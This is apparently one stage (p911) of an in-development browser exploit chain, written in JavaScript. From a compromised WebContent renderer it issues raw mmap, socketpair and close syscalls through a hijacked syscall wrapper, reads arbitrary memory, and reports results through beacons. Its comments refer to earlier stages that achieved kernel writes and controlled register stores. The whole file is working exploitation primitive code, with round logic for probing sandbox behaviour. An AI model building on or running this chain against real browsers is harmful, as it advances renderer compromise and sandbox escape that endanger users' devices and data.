// p911 -- is socketpair's EFAULT about WHERE sv lives, or about the call? (bench hex0x42424242, 2026-12-15)
//
// WHY: p910 (2 runs) measured socketpair returning -1 errno 14 (EFAULT) from WebContent for
// both SOCK_STREAM and SOCK_DGRAM, while a control socket(AF_INET, SOCK_DGRAM) returned fd 5.
// sv was an 8-byte arena buffer. The same call with the same 8-byte buffer returned fds 5/8
// on 2026-12-10. The kernel also left 0x100 in sv[0] (malloc zeroes it), so it touched the
// buffer. p901 proved the kernel WRITES into an arena buffer (recvfrom, 456 bytes) and p907
// proved store_rax lands on an mmap page. So three places for sv, one call each, errno after:
//
//   r0  mmap(0, 0x4000, 3, 0x1002, 0xffffffff, 0) -> page          (the p905 shape)
//   r1  socketpair(AF_UNIX, SOCK_STREAM, 0, arena8) ; __error()   (the p910 case, as control)
//   r2  socketpair(AF_UNIX, SOCK_STREAM, 0, arena512+0x100) ; __error()
//   r3  socketpair(AF_UNIX, SOCK_STREAM, 0, page) ; __error()
//   r4  readback of all three sv slots; close any fds returned; SV_SUM
// Read-only apart from the socketpairs. errno read only after a -1.
//
// READING:
//   arena8 -1/EFAULT, arena512 -1/EFAULT, page 0      -> the arena is not writable by socketpair; use mmap'd sv
//   arena8 -1/EFAULT, arena512 0, page 0               -> position-dependent inside the arena
//   all three -1/EFAULT                               -> not about sv: the call itself is refused on this boot
//   arena8 0                                          -> p910's EFAULT was transient
var SV = { SOCKETPAIR: 0x87, MMAP: 477, CLOSE: 6, AF_UNIX: 1, SOCK_STREAM: 1, page: 0, fds: [] };

function sv_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 5;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const errfn = () => ({ address: T.errno_fn, args: [] });
  const base = native_context.stage.backing;
  const u32 = a => stage_view.getUint32(a - base, true);
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try { const b = read_memory(Number(ptr), 4, 'ERRNO_SV'); return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0); }
    catch (e) { return 'read_failed'; }
  };
  if (!globalThis.SV) {
    globalThis.SV = SV;
    SV.a8 = malloc(8); SV.a512 = malloc(0x200);
  }
  const S = globalThis.SV;
  const record = (label, ptr) => {
    const ret = s64(P[1]); const e = (ret === -1) ? errnoAt(P[2]) : null;
    S.res[label] = { ret: ret, errno: e };
    beacon('SV_' + label.toUpperCase(), label + '=' + ret + '|errno=' + (e === null ? 'na' : e) + '|done=1'); flush_beacons();
    return ret;
  };
  if (!S.res) S.res = {};
  let plan;
  if (r === 0) {
    plan = [sc(S.MMAP, [0, 0x4000, 3, 0x1002, 0xffffffff, 0])];
  } else if (r === 1) {
    S.page = s64(P[1]);
    beacon('SV_PAGE', 'mmap=0x' + (S.page >>> 0).toString(16) + '|pageOk=' + ((S.page > 0x10000 && Number.isSafeInteger(S.page)) ? 1 : 0) + '|arena8=0x' + S.a8.toString(16) + '|arena512=0x' + S.a512.toString(16) + '|done=1'); flush_beacons();
    if (!(S.page > 0x10000 && Number.isSafeInteger(S.page))) { S.noPage = true; }
    plan = [sc(S.SOCKETPAIR, [S.AF_UNIX, S.SOCK_STREAM, 0, S.a8]), errfn()];
  } else if (r === 2) {
    record('arena8', P[2]);
    if (S.res.arena8.ret === 0) S.fds.push(u32(S.a8), u32(S.a8 + 4));
    plan = [sc(S.SOCKETPAIR, [S.AF_UNIX, S.SOCK_STREAM, 0, S.a512 + 0x100]), errfn()];
  } else if (r === 3) {
    record('arena512', P[2]);
    if (S.res.arena512.ret === 0) S.fds.push(u32(S.a512 + 0x100), u32(S.a512 + 0x104));
    if (S.noPage) { S.res.page = { ret: 'na', errno: 'no_page' }; plan = getpid(); }
    else plan = [sc(S.SOCKETPAIR, [S.AF_UNIX, S.SOCK_STREAM, 0, S.page]), errfn()];
  } else {
    if (!S.noPage) {
      record('page', P[2]);
      if (S.res.page.ret === 0) {
        let pg0 = '?', pg1 = '?';
        try { const b = read_memory(Number(S.page), 8, 'SV_PAGE_RB'); pg0 = b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24); pg1 = b[4] | (b[5] << 8) | (b[6] << 16) | (b[7] << 24); } catch (e) { pg0 = pg1 = 'read_failed'; }
        if (typeof pg0 === 'number') S.fds.push(pg0, pg1);
        S.pageRb = pg0 + ',' + pg1;
      }
    }
    const a8 = S.res.arena8, a512 = S.res.arena512, pg = S.res.page;
    const ok = x => x && x.ret === 0;
    let verdict;
    if (ok(a8)) verdict = 'ARENA8_WORKS_transient_EFAULT';
    else if (!ok(a8) && !ok(a512) && !ok(pg)) verdict = 'ALL_EFAULT_call_refused_not_sv';
    else if (!ok(a8) && ok(pg) && !ok(a512)) verdict = 'ARENA_NOT_WRITABLE_use_mmap_sv';
    else if (!ok(a8) && ok(a512)) verdict = 'ARENA_POSITION_DEPENDENT';
    else verdict = 'MIXED_' + [a8.ret, a512.ret, pg.ret].join('_');
    beacon('SV_SUM', 'arena8=' + a8.ret + '/' + a8.errno + '|arena512=' + a512.ret + '/' + a512.errno + '|page=' + pg.ret + '/' + pg.errno +
      '|page_rb=' + (S.pageRb || 'na') + '|fds=' + S.fds.join(',') + '|verdict=' + verdict + '|done=1');
    flush_beacons();
    plan = [];
    for (const fd of S.fds) if (fd > 0 && fd < 64) plan.push(sc(S.CLOSE, [fd]));
    plan.push(getpid()[0]);
  }
  globalThis.POC_TAGS = ['c0', 'c1'];
  return plan;
}

function sv_done() {
  return (globalThis.POC_ROUND || 0) >= 4;
}

var poc_run = sv_run;
var poc_done = sv_done;
